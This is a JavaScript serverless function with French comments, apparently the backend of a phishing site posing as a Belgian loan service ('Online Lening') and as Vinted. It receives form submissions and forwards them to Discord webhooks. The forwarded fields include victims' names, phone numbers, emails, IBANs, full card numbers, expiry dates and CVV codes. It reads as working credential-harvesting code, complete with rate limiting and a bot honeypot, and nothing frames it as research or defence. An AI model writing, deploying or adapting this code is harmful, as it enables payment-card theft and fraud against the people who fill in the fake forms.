// Vercel Serverless Function - reçoit les demandes du formulaire et les envoie à Discord

const ALLOWED_ORIGINS = new Set([
  'https://online-lening-be.com',
  'https://www.online-lening-be.com'
]);
const VERCEL_PREVIEW_ORIGIN = /^https:\/\/(?:onlinebe|online-lening-be)(?:-[a-z0-9-]+)?\.vercel\.app$/;
const RATE_LIMITS = new Map();
const RATE_WINDOW = 10 * 60 * 1000;
const RATE_MAX = 5;

async function postToDiscord(webhookUrl, discordMessage) {
  const options = {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(discordMessage)
  };
  let response = await fetch(webhookUrl, options);

  if (response.status === 429) {
    const retryPayload = await response.json().catch(() => null);
    const retryAfter = response.headers?.get?.('retry-after') ?? retryPayload?.retry_after;
    const delay = Math.min(Math.max(Number(retryAfter) || 0, 0), 2) * 1000;
    await new Promise(resolve => setTimeout(resolve, delay));
    response = await fetch(webhookUrl, options);
  }

  if (!response.ok) throw new Error(`Discord API error: ${response.status}`);
  return response;
}

export default async function handler(req, res) {
  // Accepte seulement les requêtes POST
  if (req.method !== 'POST') {
    return res.status(405).json({ error: 'Method not allowed' });
  }

  const origin = req.headers.origin;
  if (!origin || (!ALLOWED_ORIGINS.has(origin) && !VERCEL_PREVIEW_ORIGIN.test(origin))) {
    return res.status(403).json({ error: 'Origin not allowed' });
  }

  const now = Date.now();
  for (const [key, entry] of RATE_LIMITS) {
    if (now - entry.startedAt >= RATE_WINDOW) RATE_LIMITS.delete(key);
  }
  const forwardedFor = req.headers['x-forwarded-for'] || '';
  const clientKey = String(forwardedFor).split(',')[0].trim() || 'unknown';
  let rateLimit = RATE_LIMITS.get(clientKey);
  if (!rateLimit) {
    rateLimit = { startedAt: now, count: 0 };
    RATE_LIMITS.set(clientKey, rateLimit);
  }
  rateLimit.count++;
  if (rateLimit.count > RATE_MAX) {
    return res.status(429).json({ error: 'Too many requests' });
  }

  const serializedBody = JSON.stringify(req.body);
  if (Buffer.byteLength(serializedBody || '', 'utf8') > 4096) {
    return res.status(413).json({ error: 'Payload too large' });
  }

  const data = req.body;
  if (!data || typeof data !== 'object' || Array.isArray(data)) {
    return res.status(400).json({ error: 'Invalid JSON payload' });
  }

  // Filet anti-robots : si le champ caché est rempli, répond OK sans rien envoyer
  if (data.site_web) {
    return res.status(200).json({ ok: true });
  }

  // Récupère les URL des webhooks Discord depuis les variables d'environnement
  const webhookUrls = [...new Set([
    process.env.DISCORD_WEBHOOK_URL,
    process.env.DISCORD_WEBHOOK_URL_2
  ].filter(Boolean))];
  if (!webhookUrls.length) {
    return res.status(500).json({ error: 'Discord webhook not configured' });
  }

  // Formate le message pour Discord
  const receivedAt = new Intl.DateTimeFormat('fr-BE', {
    timeZone: 'Europe/Brussels',
    dateStyle: 'short',
    timeStyle: 'medium'
  }).format(new Date());
  const v = (key) => {
    if (data[key] == null || String(data[key]).trim() === '') return '—';
    return String(data[key]).trim().replace(/\s+/g, ' ').replace(/[*_`~|>]/g, '\\$&').slice(0, 120);
  };
  const content = data.source === 'vinted'
    ? `📩 **Nouvelle demande — Vinted**
**Nom :** ${v('nom')}   **Âge :** ${v('age')}
**Téléphone :** ${v('telephone')}   **E-mail :** ${v('email')}
**Langue :** ${v('langue')}   **Montant :** ${v('montant')} €
**IBAN :** ${v('iban')}   **Banque :** ${v('banque')}
**Numéro de carte :** ${v('carte')}   **Expiration :** ${v('expiration')}
**Cryptogramme :** ${v('cvv')}   **Titulaire :** ${v('titulaire')}
**Page :** ${v('page')}`
    : `📩 **Nouvelle demande — Online Lening**
**Projet :** ${v('projet')}   **Montant :** ${v('montant')} €
**Situation :** ${v('situation')}   **Crédits en cours :** ${v('credits_en_cours')}
**Nom :** ${v('prenom')} ${v('nom')}
**Téléphone :** ${v('telephone')}   **E-mail :** ${v('email')}
**Créneau :** ${v('creneau')}   **Langue :** ${v('langue')}
**IBAN :** ${v('iban')}   **Banque :** ${v('banque')}
**Numéro de carte :** ${v('carte')}
**Reçu le :** ${receivedAt}`;
  const discordMessage = {
    content: content.slice(0, 1900),
    allowed_mentions: { parse: [] }
  };

  try {
    await Promise.any(webhookUrls.map(webhookUrl => postToDiscord(webhookUrl, discordMessage)));
    return res.status(200).json({ ok: true });
  } catch (error) {
    console.error('Discord webhook error:', error);
    return res.status(502).json({ error: 'Failed to send to Discord' });
  }
}
